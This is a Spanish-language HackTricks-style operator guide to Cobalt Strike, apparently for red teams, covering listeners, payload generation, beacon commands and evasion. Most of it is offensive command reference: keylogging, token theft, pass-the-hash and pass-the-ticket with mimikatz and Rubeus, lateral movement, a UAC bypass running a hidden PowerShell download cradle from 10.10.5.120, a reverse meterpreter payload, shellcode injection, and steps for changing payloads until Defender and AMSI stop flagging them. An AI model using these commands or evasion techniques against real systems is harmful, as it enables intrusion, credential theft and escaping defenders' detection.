# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### Listeners

### <span class="translation-source-anchor" id="c2-listeners"></span>Listeners C2

`Cobalt Strike -> Listeners -> Add/Edit`; luego puedes seleccionar dónde escuchar, qué tipo de beacon usar (http, dns, smb...) y más.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Listeners Peer2Peer

Los beacons de estos listeners no necesitan comunicarse directamente con el C2; pueden comunicarse con él a través de otros beacons.

`Cobalt Strike -> Listeners -> Add/Edit`; luego debes seleccionar los beacons TCP o SMB

* El **beacon TCP establecerá un listener en el puerto seleccionado**. Para conectarte a un beacon TCP, usa el comando `connect <ip> <port>` desde otro beacon
* El **beacon SMB escuchará en un pipename con el nombre seleccionado**. Para conectarte a un beacon SMB, debes usar el comando `link [target] [pipe]`.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Generar y alojar payloads

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Generar payloads en archivos

`Attacks -> Packages ->`

* **`HTMLApplication`** para archivos HTA
* **`MS Office Macro`** para un documento de Office con una macro
* **`Windows Executable`** para un .exe, .dll o .exe de servicio
* **`Windows Executable (S)`** para un .exe, .dll o .exe de servicio **stageless** (mejor stageless que staged, menos IoCs)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Generar y alojar payloads

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` Esto generará un script/ejecutable para descargar el beacon desde Cobalt Strike en formatos como: bitsadmin, exe, powershell y python

#### <span class="translation-source-anchor" id="host-payloads"></span>Alojar payloads

Si ya tienes el archivo que quieres alojar en un servidor web, ve a `Attacks -> Web Drive-by -> Host File` y selecciona el archivo que quieras alojar y la configuración del servidor web.

### <span class="translation-source-anchor" id="beacon-options"></span>Opciones del beacon

<details>
<summary>Opciones y comandos del beacon</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Implantes personalizados / Beacons de Linux

- Un agente personalizado solo necesita comunicarse mediante el protocolo HTTP/S del Team Server de Cobalt Strike (perfil C2 malleable predeterminado) para registrarse, realizar el check-in y recibir tareas. Implementa los mismos URI, encabezados y cifrado de metadatos definidos en el perfil para reutilizar la interfaz de Cobalt Strike para asignar tareas y mostrar resultados.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Un script Aggressor (p. ej., `CustomBeacon.cna`) puede integrar la generación de cargas útiles para el beacon que no es de Windows, de modo que los operadores puedan seleccionar el listener y generar cargas útiles ELF directamente desde la interfaz gráfica.
- Ejemplos de manejadores de tareas de Linux expuestos al Team Server: `sleep`, `cd`, `pwd`, `shell` (ejecutar comandos arbitrarios), `ls`, `upload`, `download` y `exit`. Estos se asignan a los ID de tarea esperados por el Team Server y deben implementarse en el servidor para devolver los resultados en el formato adecuado.
- Se puede añadir compatibilidad con BOF en Linux cargando Beacon Object Files en el proceso mediante [ELFLoader de TrustedSec](https://github.com/trustedsec/ELFLoader) (también admite BOF de estilo Outflank), lo que permite ejecutar postexplotación modular dentro del contexto y con los privilegios del implante, sin crear procesos nuevos.<sup>[[2]](#references)[[3]](#references)</sup>
  Para conocer las salvedades sobre formatos de cargador de Linux y límites entre procesos, junto con un ejemplo separado de asignación de tareas BOF, consulta [Formatos de cargador BOF de Linux y límites entre procesos](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries).
- Integra un manejador SOCKS en el beacon personalizado para mantener la misma capacidad de pivoting que los Beacons de Windows: cuando el operador ejecuta `socks <port>`, el implante debe abrir un proxy local para enrutar las herramientas del operador a través del host Linux comprometido hacia las redes internas.

## Opsec

### Execute-Assembly

**`execute-assembly`** utiliza un **proceso sacrificial** mediante la inyección remota de procesos para ejecutar el programa indicado. Esto genera mucho ruido, ya que para inyectar dentro de un proceso se utilizan ciertas API de Windows que todos los EDR supervisan. Sin embargo, hay algunas herramientas personalizadas que pueden usarse para cargar algo en el mismo proceso:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- En Cobalt Strike también puedes usar BOF (Beacon Object Files): [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

El script Aggressor `https://github.com/outflanknl/HelpColor` crea el comando `helpx` en Cobalt Strike, que añade colores a los comandos para indicar si son BOF (verde), si son Frok&Run (amarillo) o similares, o si son ProcessExecution, inyección o similares (rojo). Esto ayuda a saber qué comandos son más sigilosos.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Ejecución posterior moderna en proceso

Las versiones recientes añaden dos alternativas para cuando un BOF COFF clásico resulta demasiado limitado:

- **Beacon Interpreter** compila C en el Team Server a bytecode intermedio y lo ejecuta en una VM integrada en Beacon. El bytecode sigue siendo datos en lugar de código ejecutable nativo, por lo que esto evita la asignación adicional de memoria ejecutable y la transición de permisos de RW a RX que normalmente se necesitan para cargar un BOF. Los scripts pueden importar la API de Beacon y declarar prototipos de resolución dinámica de funciones (DFR) al estilo BOF.
- **BOF-PE** carga un EXE o DLL completo en el Beacon actual. Este formato admite importaciones PE normales, manejo de excepciones, C++ más avanzado y bibliotecas externas, a la vez que conserva la API de Beacon. Es más pesado que un BOF COFF pequeño, así que úsalo solo cuando el entorno de ejecución adicional resulte útil.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Estos mecanismos reducen las señales relacionadas con el cargador, no la telemetría generada por las acciones del script ni por las llamadas a la API de Windows.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Actúa como el usuario

Podrías comprobar eventos como `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents`: 

- Security EID 4624: comprueba todos los inicios de sesión interactivos para conocer el horario habitual de actividad.
- System EID 12,13: comprueba la frecuencia de apagados/inicios/suspensiones.
- Security EID 4624/4625: comprueba los intentos NTLM entrantes válidos/no válidos.
- Security EID 4648: este evento se genera cuando se usan credenciales en texto sin cifrar para iniciar sesión. Si lo generó un proceso, es posible que el binario tenga las credenciales en texto sin cifrar en un archivo de configuración o dentro del código.

Al usar `jump` desde Cobalt Strike, es mejor usar el método `wmi_msbuild` para que el nuevo proceso parezca más legítimo.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Usa cuentas de equipo

Es habitual que los defensores comprueben los comportamientos extraños generados por los usuarios y **excluyan de su supervisión las cuentas de servicio y las cuentas de equipo como `*$`**. Podrías usar estas cuentas para realizar movimientos laterales o escaladas de privilegios.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Usa payloads sin etapas

Los payloads sin etapas generan menos ruido que los que tienen etapas porque no necesitan descargar una segunda etapa del servidor C2. Esto significa que no generan tráfico de red después de la conexión inicial, por lo que es menos probable que las defensas basadas en la red los detecten.

### <span class="translation-source-anchor" id="tokens--token-store"></span>Tokens y almacén de tokens

Ten cuidado al robar o generar tokens, porque un EDR podría enumerar los tokens de los hilos y detectar un **token perteneciente a otro usuario** o incluso a SYSTEM dentro del proceso.

Esto permite almacenar tokens **por beacon**, por lo que no es necesario robar el mismo token una y otra vez. Esto es útil para los movimientos laterales o cuando necesitas usar varias veces un token robado:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

Al moverse lateralmente, suele ser mejor **robar un token que generar uno nuevo** o realizar un ataque pass-the-hash.

### <span class="translation-source-anchor" id="guardrails"></span>Barreras de seguridad

Cobalt Strike tiene una función llamada **Guardrails** que ayuda a impedir el uso de ciertos comandos o acciones que los defensores podrían detectar. Guardrails se pueden configurar para bloquear comandos específicos, como `make_token`, `jump`, `remote-exec` y otros que se usan habitualmente para los movimientos laterales o la escalada de privilegios.

Además, el repositorio [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) también contiene algunas comprobaciones e ideas que podrías tener en cuenta antes de ejecutar un payload.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Cifrado de tickets

En un AD, ten cuidado con el cifrado de los tickets. De forma predeterminada, algunas herramientas usan cifrado RC4 para los tickets Kerberos, que es menos seguro que el cifrado AES; además, los entornos actualizados usan AES de forma predeterminada. Los defensores que supervisan los algoritmos de cifrado débiles pueden detectar esto.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Evita los valores predeterminados

Al usar Cobalt Strike, de forma predeterminada, las canalizaciones SMB tendrán los nombres `msagent_####` y `"status_####`. Cambia esos nombres. Es posible comprobar los nombres de las canalizaciones existentes desde Cobalt Strike con el comando: `ls \\.\pipe\`

Además, con las sesiones SSH se crea una canalización llamada `\\.\pipe\postex_ssh_####`. Cámbiala con `set ssh_pipename "<new_name>";`.

También, en los ataques de explotación de postex, las canalizaciones `\\.\pipe\postex_####` se pueden modificar con `set pipename "<new_name>"`.

En los perfiles de Cobalt Strike también puedes modificar aspectos como:

- Evitar usar `rwx`
- Cómo funciona el comportamiento de inyección de procesos (qué API se usarán) en el bloque `process-inject {...}`
- Cómo funciona «fork and run» en el bloque `post-ex {…}`
- El tiempo de suspensión
- El tamaño máximo de los binarios que se cargarán en memoria
- La huella de memoria y el contenido de las DLL con el bloque `stage {...}`
- El tráfico de red

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask y BeaconGate

Sleepmask transforma Beacon y sus asignaciones de heap registradas mientras está inactivo y luego las restaura para ejecutar tareas. Las versiones actuales ofrecen un valor predeterminado evasivo, pero los BOF de Sleepmask personalizados siguen siendo útiles cuando los requisitos de disposición de memoria, asignación o pila de llamadas son diferentes. A partir de la versión 4.13, el Sleepmask predeterminado también falsifica la dirección de retorno de las API a las que se llama mediante BeaconGate.<sup>[[8]](#references)</sup>

**BeaconGate** amplía este diseño más allá de `Sleep`: las llamadas seleccionadas a WinAPI se representan como estructuras `FUNCTION_CALL` y se reenvían al BOF de Sleepmask, que puede enmascarar Beacon mientras se ejecuta la llamada. El perfil puede habilitar una categoría (`Comms`, `Core`, `Cleanup` o `All`) o solo API individuales:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

Para una API incluida en `beacon_gate`, la puerta tiene prioridad sobre `syscall_method`; las API que no estén incluidas aún pueden usar el método de syscall configurado. `beacon_gate disable` y `beacon_gate enable` activan y desactivan la función durante la ejecución. Evita habilitar `All` a ciegas: comandos como `ps` llaman repetidamente a `OpenProcess`/`CloseHandle` y pueden provocar un pico de CPU cuando cada llamada enmascara y desenmascara Beacon. Sleepmask-VS proporciona un estado simulado de Beacon/Sleepmask para depurar puertas personalizadas sin tener que probarlas repetidamente mediante un implante activo.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Inyecciones ruidosas en procesos

Al inyectar código en un proceso, esto suele ser muy ruidoso, porque **ningún proceso normal suele realizar esta acción y las formas de hacerlo son muy limitadas**. Por lo tanto, podría ser detectado por sistemas de detección basados en el comportamiento. Además, también podría ser detectado por EDR que escaneen la red en busca de **hilos que contengan código que no esté en disco** (aunque esto es común en procesos como los navegadores que usan JIT). Ejemplo: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | Relaciones entre PID y PPID

Al iniciar un proceso nuevo, es importante **mantener una relación normal entre procesos padre e hijo** para evitar la detección. Si svchost.exec está ejecutando iexplorer.exe, parecerá sospechoso, ya que svchost.exe no es el padre de iexplorer.exe en un entorno Windows normal.

Cuando se inicia un nuevo beacon en Cobalt Strike, de forma predeterminada se crea un proceso que usa **`rundll32.exe`** para ejecutar el nuevo listener. Esto no es muy sigiloso y los EDR pueden detectarlo fácilmente. Además, `rundll32.exe` se ejecuta sin ningún argumento, lo que lo hace aún más sospechoso.

Con el siguiente comando de Cobalt Strike, puedes especificar un proceso diferente para iniciar el nuevo beacon, lo que lo hace menos detectable:

```bash
spawnto x86 svchost.exe
```

También puedes cambiar esta configuración **`spawnto_x86` y `spawnto_x64`** en un perfil.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Redirigir el tráfico del atacante

A veces los atacantes necesitan poder ejecutar herramientas localmente, incluso en máquinas Linux, y hacer que el tráfico de las víctimas llegue a la herramienta (p. ej., NTLM relay).

Además, a veces, para realizar un ataque pass-the-hash o pass-the-ticket, es más sigiloso que el atacante **agregue este hash o ticket a su propio proceso LSASS** localmente y luego pivote desde allí en lugar de modificar un proceso LSASS de una máquina víctima.

Sin embargo, debes tener **cuidado con el tráfico generado**, ya que podrías estar enviando tráfico poco habitual (¿Kerberos?) desde el proceso de tu backdoor. Para esto, podrías pivotar a un proceso del navegador (aunque podrían atraparte inyectándote en un proceso, así que piensa en una forma sigilosa de hacerlo).


### <span class="translation-source-anchor" id="avoiding-avs"></span>Evitar los AV

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>Evasión de AV/AMSI/ETW

Consulta la página:


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

Por lo general, en `/opt/cobaltstrike/artifact-kit` puedes encontrar el código y las plantillas precompiladas (en `/src-common`) de las cargas útiles que Cobalt Strike usará para generar los beacons binarios.

Al usar [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) con el backdoor generado (o simplemente con la plantilla compilada), puedes encontrar qué está haciendo que Defender se active. Suele ser una cadena. Por lo tanto, puedes modificar el código que genera el backdoor para que esa cadena no aparezca en el binario final.

Después de modificar el código, ejecuta `./build.sh` desde el mismo directorio y copia la carpeta `dist-pipe/` al cliente de Windows en `C:\Tools\cobaltstrike\ArtifactKit`.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

No olvides cargar el script agresivo `dist-pipe\artifact.cna` para indicar a Cobalt Strike que use los recursos del disco que queremos y no los que ya están cargados.

#### <span class="translation-source-anchor" id="resource-kit"></span>Kit de recursos

La carpeta ResourceKit contiene las plantillas para las cargas útiles basadas en scripts de Cobalt Strike, incluidos PowerShell, VBA y HTA.

Usando [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) con las plantillas, puedes averiguar qué es lo que no le gusta a Defender (AMSI en este caso) y modificarlo:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

Modificando las líneas detectadas, se puede generar una plantilla que no será detectada.

No olvides cargar el script agresivo `ResourceKit\resources.cna` para indicarle a Cobalt Strike que use los recursos del disco que queremos y no los que ya están cargados.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>Hooks de funciones | Syscall

El hooking de funciones es un método muy común que usan los ERD para detectar actividad maliciosa. Cobalt Strike permite evadir estos hooks usando **syscalls** en lugar de las llamadas estándar a la API de Windows con la configuración **`None`**, usando la versión `Nt*` de una función con la opción **`Direct`**, o simplemente saltándose la función `Nt*` con la opción **`Indirect`** en el perfil malleable. Dependiendo del sistema, una opción podría ser más sigilosa que otra.

Esto se puede configurar en el perfil o mediante el comando **`syscall-method`**.

 Sin embargo, esto también podría generar ruido.

Una opción que ofrece Cobalt Strike para evadir los hooks de funciones es eliminarlos con: [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

También puedes comprobar qué funciones tienen hooks con [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) o [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector)




<details>
<summary>Comandos varios de Cobalt Strike</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Cobalt Strike Linux Beacon (PoC de implant personalizado)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [ELFLoader y BOF de Linux de TrustedSec](https://github.com/trustedsec/ELFLoader)
- [3] [Plantilla de BOF nix de Outflank](https://github.com/outflanknl/nix_bof_template)
- [4] [Análisis de Unit42 sobre el cifrado de metadatos de Cobalt Strike](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [Diario de SANS ISC sobre el tráfico de Cobalt Strike](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [CobaltStrikeParser de SentinelOne](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: Perdido en la traducción](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: A través de BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
